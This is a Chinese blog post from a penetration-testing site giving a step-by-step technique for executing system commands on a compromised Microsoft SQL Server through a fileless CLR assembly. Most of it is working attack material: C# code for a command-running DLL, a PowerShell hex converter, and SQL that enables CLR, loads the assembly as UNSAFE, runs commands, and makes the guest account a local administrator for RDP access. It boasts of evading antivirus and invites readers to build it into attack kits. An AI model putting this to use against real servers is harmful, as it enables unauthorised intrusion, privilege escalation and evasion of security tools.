---
title: 横向 - Mssql 常规利用-CLR不落地免杀执行 - 渗透测试中心
url: https://www.cnblogs.com/backlion/p/24070490
source: 博客园 - 渗透测试中心
date: 2026-12-24
fetch_date: 2026-12-25T08:18:12.670957
---

# 横向 - Mssql 常规利用-CLR不落地免杀执行 - 渗透测试中心

* [![博客园logo](//assets.cnblogs.com/logo.svg)](https://www.cnblogs.com/ "开发者的网上家园")
* [会员](https://cnblogs.vip/)
* [周边](https://cnblogs.vip/store)
* [新闻](https://news.cnblogs.com/)
* [博问](https://q.cnblogs.com/)
* [闪存](https://ing.cnblogs.com/)
* [赞助商](https://www.cnblogs.com/cmt/p/19316348)
* [Chat2DB](https://chat2db-ai.com/)

* ![搜索](//assets.cnblogs.com/icons/search.svg)
  ![搜索](//assets.cnblogs.com/icons/enter.svg)
  + ![搜索](//assets.cnblogs.com/icons/search.svg)

    所有博客
  + ![搜索](//assets.cnblogs.com/icons/search.svg)

    当前博客
* [![写随笔](//assets.cnblogs.com/icons/newpost.svg)](https://i.cnblogs.com/EditPosts.aspx?opt=1 "写随笔")
  [![我的博客](//assets.cnblogs.com/icons/myblog.svg)](https://www.cnblogs.com/my "我的博客")
  [![短消息](//assets.cnblogs.com/icons/message.svg)](https://msg.cnblogs.com/ "短消息")
  ![简洁模式](//assets.cnblogs.com/icons/lite-mode-on.svg)

  [![用户头像](//assets.cnblogs.com/icons/avatar-default.svg)](https://home.cnblogs.com/)

  [我的博客](https://www.cnblogs.com/my)
  [我的园子](https://home.cnblogs.com/)
  [账号设置](https://account.cnblogs.com/settings/account)
  [会员中心](https://vip.cnblogs.com/my)
  简洁模式 ...
  退出登录

  [注册](https://account.cnblogs.com/signup)
  登录

[![返回主页](/skins/custom/images/logo.gif)](https://www.cnblogs.com/backlion/)

# [渗透测试中心](https://www.cnblogs.com/backlion)

##

* [博客园](https://www.cnblogs.com/)
* [首页](https://www.cnblogs.com/backlion/)
* [新随笔](https://i.cnblogs.com/EditPosts.aspx?opt=1)
* [联系](https://msg.cnblogs.com/send/%E6%B8%97%E9%80%8F%E6%B5%8B%E8%AF%95%E4%B8%AD%E5%BF%83)
* [管理](https://i.cnblogs.com/)
* 订阅
  [![订阅](/skins/coffee/images/xml.gif)](https://www.cnblogs.com/backlion/rss/)

# [横向 - Mssql 常规利用-CLR不落地免杀执行](https://www.cnblogs.com/backlion/p/24070490 "发布于 2026-12-24 21:14")

### 实战场景:

已有 sa 密码,由于未知原因,目标 mssql 的 xp\_cmshell, SP\_OACreate ...均无法再正常利用,且目标机器无法正常出网,windows 2012 的 64 位系统,系统装有 ESET File
Security 6.3.12006.0,mssql 版本为 2008r2 暂且猜测其 mssql 服务未被降权,现在想利用 clr 直接实现远程不落地免杀执行系统命令,从而达到提权目的,为进一步完整控制目标系
统做准备,不多废话,来看具体利用过程

### 具体步骤：

第一步,先写个 dll , dll 功能很简单[ 命令执行函数 ],如下
using System;
using System.Data;
using System.Diagnostics;
using System.Data.SqlTypes;
using Microsoft.SqlServer.Server;
using System.Threading;
using System.Runtime.InteropServices;
namespace Hi.Test{
public class SQLClr{
public static string Run(string proc,string arg){
try
{
Process p=new Process();
p.StartInfo.FileName=proc;
p.StartInfo.Arguments=arg;
p.StartInfo.UseShellExecute=false;
p.StartInfo.RedirectStandardOutput=true;
p.StartInfo.RedirectStandardError=true;
p.Start();
p.WaitForExit();
return p.StandardOutput.ReadToEnd()+p.StandardError.ReadToEnd();
}
catch(Exception ex)
{
return ex.ToString();
}
}
public static void RunProc(string proc,string arg)
{
SqlDataRecord record = new SqlDataRecord(new SqlMetaData("ret",SqlDbType.NVarChar,4000));
SqlContext.Pipe.SendResultsStart(record);
record.SetString(0,Run(proc,arg));
SqlContext.Pipe.SendResultsRow(record);
SqlContext.Pipe.SendResultsEnd();
}
public static string ProcessArch()
{
return Marshal.SizeOf(typeof(IntPtr))==8?"x64":"x86";
}
[DllImport("kernel32.dll")]
static extern IntPtr VirtualAlloc(IntPtr lpStartAddr,uint size, uint flAllocationType, uint flProtect);
}}
而后,本地编译,生成 exec.dll
# C:\Windows\Microsoft.NET\Framework\v2.0.50727\csc.exe /target:library c:\exec.cs

![](https://img2024.cnblogs.com/blog/1049983/202612/1049983-20261224211420780-2120830197.png)

第二步,因为后续是要不落地执行的,所以还要继续在本地将上面的那个 dll 打成 hex,此处还是用之前的 powershell 转换脚本来搞
$assemblyFile = "c:\exec.dll"
$stringBuilder = New-Object -Type System.Text.StringBuilder
$stringBuilder.Append("CREATE ASSEMBLY [my\_assembly] AUTHORIZATION [dbo] FROM `n0x") | Out-Null
$fileStream = [IO.File]::OpenRead($assemblyFile)
while (($byte = $fileStream.ReadByte()) -gt -1) {
$stringBuilder.Append($byte.ToString("X2")) | Out-Null
}
$stringBuilder.AppendLine("`nWITH PERMISSION\_SET = UNSAFE") | Out-Null
$stringBuilder.AppendLine("GO") | Out-Null
$stringBuilder.AppendLine(" ") | Out-Null
$stringBuilder.AppendLine("CREATE PROCEDURE [dbo].[clr\_exec] @execCommand NVARCHAR (4000) AS EXTERNAL NAME
[my\_assembly].[StoredProcedures].[clr\_exec];") | Out-Null
$stringBuilder.AppendLine("GO") | Out-Null
$stringBuilder.AppendLine(" ") | Out-Null
$stringBuilder.AppendLine("EXEC[dbo].[clr\_exec] 'whoami'") | Out-Null
$stringBuilder.AppendLine("GO") | Out-Null
$stringBuilder.AppendLine(" ") | Out-Null
$stringBuilder.ToString() -join "" | Out-File c:\exec.txt
PS C:\Windows\Temp> Import-Module .\exec.ps1

![](https://img2024.cnblogs.com/blog/1049983/202612/1049983-20261224211421671-480836072.png)

第三步,利用 socks 连到目标内网指定 mssql

![](https://img2024.cnblogs.com/blog/1049983/202612/1049983-20261224211422395-201393353.jpg)

紧接着,开始利用上面的那段 hex 创建存储过程,执行系统命令,注意,实际中语句单步分开执行,另外,输出结果如果太多可以直接存到本地文件里看,方便点
use msdb;
alter database master set trustworthy on;
exec sp\_configure 'show advanced options',1;reconfigure;exec sp\_configure 'clr enabled',1;reconfigure;
-- 创建一个名为sysinfo的存储过程
create assembly sysinfo from 0x4D5A90000300000004000000FFFF0000B8000000000000004000000000000000000000000000000000000000000000000\*\*\*\*\*
with permission\_set=unsafe;
create procedure sysinfo\_run\_proc(@proc nvarchar(max),@arg nvarchar(max)) as external name sysinfo.[Hi.Test.SQLClr].RunProc;
create function sysinfo\_run(@proc nvarchar(max),@arg nvarchar(max)) returns nvarchar(max) as external name sysinfo.[Hi.Test.SQLClr].Run;
select msdb.dbo.sysinfo\_run('whoami','/user');
select msdb.dbo.sysinfo\_run('query','user');
select msdb.dbo.sysinfo\_run('wmic','OS get Caption,CSDVersion,OSArchitecture,Version');
-- 上面已经说过,因某些未知原因,目标内网mssql机器暂无法正常出网,故先尝试激活guest 而后rdp连之
select msdb.dbo.sysinfo\_run('net','user guest /active:yes');
select msdb.dbo.sysinfo\_run('net','user guest admin!@#45');
select msdb.dbo.sysinfo\_run('net','localgroup administrators guest /add');
select msdb.dbo.sysinfo\_run('net','user guest Psdfp23!@#easdfs');
select msdb.dbo.sysinfo\_run('net','user guest /active:no');
select msdb.dbo.sysinfo\_run('net','localgroup administrators guest /del');
-- 最后,用完记得顺手删除刚刚创建的存储过程,并将目标clr恢复至原状
drop function sysinfo\_run;
drop procedure sysinfo\_run\_proc;
drop assembly sysinfo;
exec sp\_configure 'clr enabled',0;RECONFIGURE WITH OVERRIDE;exec sp\_configure 'show advanced options',0;RECONFIGURE WITH OVERRIDE;

![](https://img2024.cnblogs.com/blog/1049983/202612/1049983-20261224211423213-1057343242.jpg)

最终实际效果如下

![](https://img2024.cnblogs.com/blog/1049983/202612/1049983-20261224211423960-1793561131.jpg)

### 小结:

实践证明,此执行方式可有效规避绝大部分杀软的执行拦截[包括境内的 360],既然能正常执行命令,其实后续能进行的其它操作就很多了,此处激活 guest 连 rdp 只是单纯为了演示效
果,并不是最终目的[ 顺带多说一句,其实此处的这种直接激活 guest 账号添加到管理组的操作,实际上很容易触发 360 报警拦截 ],所以,接下来具体该怎么用,关键还得看弟兄们自己,
思路别太局限,另外,有兴趣的弟兄,可以自行尝试将此执行方式集成到自己的 mssql 攻击利用套件中,比如,一键远程开启 clr,远程执行命令,回显结果,这样实战中会更灵活方便一
些,clr 扩展性较强,所以...实际利用远不止这些,废话就先到这儿,东西告诉大家,怎么用完全在自己,有任何问题,欢迎弟兄们及时反馈,非常感谢,祝好运

[来自为知笔记(Wiz)](http://www.wiz.cn/i/86eb9c97 "来自为知笔记(Wiz)")

posted @
2026-12-24 21:14
[渗透测试中心](https://www.cnblogs.com/backlion)
阅读(14)
评论(0)

收藏
[举报](https://report.cnblogs.com?targetLink=https%3A%2F%2Fwww.cnblogs.com%2Fbacklion%2Fp%2F24070490&targetId=24070490&targetType=0)

刷新页面[返回顶部](#top)

[![](https://img2024.cnblogs.com/blog/35695/202612/35695-20261214222148999-278078143.jpg)](https://www.corexpertdata.com/x/tfbky_bkybanner)

### 公告

[博客园](https://www.cnblogs.com/)
  ©  2004-2026

[![](//assets.cnblogs.com/images/ghs.png)浙公网安备 33010602011771号](http://www.beian.gov.cn/portal/registerSystemInfo?recordcode=33010602011771)
[浙ICP备2021040463号-3](https://beian.miit.gov.cn)